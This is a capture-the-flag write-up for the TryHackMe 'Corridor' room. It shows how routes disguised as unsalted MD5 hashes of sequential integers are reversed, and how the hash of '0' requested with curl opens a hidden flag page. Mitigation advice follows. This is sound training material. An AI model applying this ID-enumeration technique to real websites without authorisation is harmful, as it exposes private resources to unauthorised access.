# Corridor - Hashed IDOR & Predictable Object Reference Report

| Field | Detail |
| :--- | :--- |
| **Platform** | TryHackMe |
| **Room / Challenge** | Corridor |
| **Category** | Web Exploitation / IDOR |
| **Difficulty** | Easy |
| **Tools** | Web Browser (`Ctrl+U` View Source), `md5sum`, `curl` |
| **Artifacts** | Web application (`/static/img/corridor.png`, HTML `<map>` image map) |
| **Date completed** | 2026-12-14 |
| **Status** | Completed |

## Objective
Identify and exploit an Insecure Direct Object Reference (IDOR) vulnerability masked behind unsalted MD5 hashes by decoding the HTML image map routes and enumerating predictable boundary values to uncover the hidden flag endpoint.

## Lab Environment
- **Platform:** TryHackMe target web server (`http://<TARGET_IP>`)
- **Files provided:** Live web application serving a clickable hallway image map with 13 hashed routes
- **Constraints:** Black-box web interaction; raw flag strings are redacted per TryHackMe publishing guidelines

## Background
Insecure Direct Object Reference (IDOR) occurs when an application exposes direct references to internal objects or routes without enforcing server-side authorization checks. Developers occasionally attempt to hide sequential identifiers (such as `1` through `13`) by hashing them with unsalted algorithms like MD5 (`c4ca4238a0b923820dcc509a6f75849b` for `1`). Because unsalted hashes of predictable sequential integers are deterministic and easily reversed, an attacker who identifies the underlying sequence can compute adjacent boundary hashes (`0` or `14`) to access unlinked resources.

## Investigation

### Enumeration

1. **Client-Side Source & Image Map Analysis**
- **Method:** Navigated to `http://<TARGET_IP>` and inspected the page HTML source (`Ctrl+U`).
- **Evidence:**
  - The page loaded `/static/img/corridor.png` paired with an HTML `<map name="image-map">` containing `13` clickable `<area>` polygons:
    ```html
    <img src="/static/img/corridor.png" usemap="#image-map">
    <map name="image-map">
        <area target="" alt="c4ca4238a0b923820dcc509a6f75849b" title="c4ca4238a0b923820dcc509a6f75849b" href="c4ca4238a0b923820dcc509a6f75849b" coords="257,893,258,332,325,351,325,860" shape="poly">
        <area target="" alt="c81e728d9d4c2f636f067f89cc14862c" title="c81e728d9d4c2f636f067f89cc14862c" href="c81e728d9d4c2f636f067f89cc14862c" coords="469,766,503,747,501,405,474,394" shape="poly">
        <!-- ... 11 additional area tags ... -->
        <area target="" alt="c51ce410c124a10e0db5e4b97fc2af39" title="c51ce410c124a10e0db5e4b97fc2af39" href="c51ce410c124a10e0db5e4b97fc2af39" coords="1073,609,1081,620,1082,459,1073,463" shape="poly">
    </map>
    ```
  - All `13` `href` values were 32-character hexadecimal strings corresponding to unsalted MD5 hashes of the sequential integers `1` through `13`:
    - `1` -> `c4ca4238a0b923820dcc509a6f75849b`
    - `2` -> `c81e728d9d4c2f636f067f89cc14862c`
    - `3` -> `eccbc87e4b5ce2fe28308fd9f2a7baf3`
    - `4` -> `a87ff679a2f3e71d9181a67b7542122c`
    - `5` -> `e4da3b7fbbce2345d7772b0674a318d5`
    - `6` -> `1679091c5a880faf6fb5e6087eb1b2dc`
    - `7` -> `8f14e45fceea167a5a36dedd4bea2543`
    - `8` -> `c9f0f895fb98ab9159f51fd0297e236d`
    - `9` -> `45c48cce2e2d7fbdea1afc51c7c6ad26`
    - `10` -> `d3d9446802a44259755d38e6d163e820`
    - `11` -> `6512bd43d9caa6e02c990b0a82652dca`
    - `12` -> `c20ad4d76fe97759aa27a0c99bff6710`
    - `13` -> `c51ce410c124a10e0db5e4b97fc2af39`
- **Result:** Confirmed that the 13 visible doors led to empty rooms and uncovered the underlying predictable sequential numbering scheme (`1`–`13`).

### Exploitation

2. **Boundary Hash Generation & Hidden Endpoint Access**
- **Method:** Computed the MD5 digest for the adjacent boundary integer `0` using `printf "0" | md5sum` and requested the resulting path via `curl -s http://<TARGET_IP>/cfcd208495d565ef66e7dff9f98764da`.
- **Evidence:**
  - `printf "0" | md5sum` produced `cfcd208495d565ef66e7dff9f98764da`.
  - Requesting `/cfcd208495d565ef66e7dff9f98764da` returned `HTTP 200 OK` and rendered the hidden room page containing the flag (`[REDACTED]`).
- **Result:** Accessed the unlinked endpoint via predictable hash enumeration and retrieved the challenge flag.

## Findings

| # | Item | Location / Source | Result |
| :--- | :--- | :--- | :--- |
| 1 | Mapped room endpoints (`1`–`13`) | `http://<TARGET_IP>` (`<map name="image-map">`) | Unsalted MD5 hashes of integers `1` through `13` (empty rooms) |
| 2 | Boundary identifier (`0`) MD5 hash | `printf "0" \| md5sum` | `cfcd208495d565ef66e7dff9f98764da` |
| 3 | Unlinked hidden room endpoint | `http://<TARGET_IP>/cfcd208495d565ef66e7dff9f98764da` | `HTTP 200 OK` — Flag `[REDACTED]` |

## Analysis
The application attempted to obfuscate direct object references by replacing integer route IDs with unsalted MD5 digests. Because MD5 produces deterministic outputs and the developers used a trivial sequential input domain (`1`–`13`), reversing the visible hashes immediately exposed the pattern. Without server-side access controls or non-predictable identifiers, testing the adjacent index `0` (`cfcd208495d565ef66e7dff9f98764da`) granted direct access to an unlinked administrative/secret route.

## Detection and Mitigation
- **Detection:**
  - Monitor web server access logs for sequential or automated requests probing hashed URL paths that are not referenced in standard navigation flows (especially `404` spikes surrounding valid hashed routes).
- **Mitigation:**
  - **Enforce Server-Side Authorization:** Validate on every request that the active session has explicit permission to view the target resource rather than relying on URL secrecy.
  - **Replace Predictable Hashes with High-Entropy Tokens:** Use cryptographically random identifiers (such as `UUIDv4`) instead of unsalted hashes of sequential integers (`1, 2, 3...`).

## Key Takeaways
- **Hashing is not access control:** Obfuscating sequential IDs with unsalted MD5 or SHA-256 hashes still leaves endpoints vulnerable to enumeration once the input pattern is identified.
- **Always check boundary values:** When an application maps a visible range (such as `1` through `13`), testing adjacent boundary values (`0`, `-1`, `14`) frequently uncovers hidden or default routes.
- **Inspect image maps and client-side markup:** HTML `<map>` and `<area>` tags often expose internal routing structures and naming conventions directly in page source.

## References
- TryHackMe Room: *Corridor*
- OWASP Top 10: *A01:2021 – Broken Access Control*
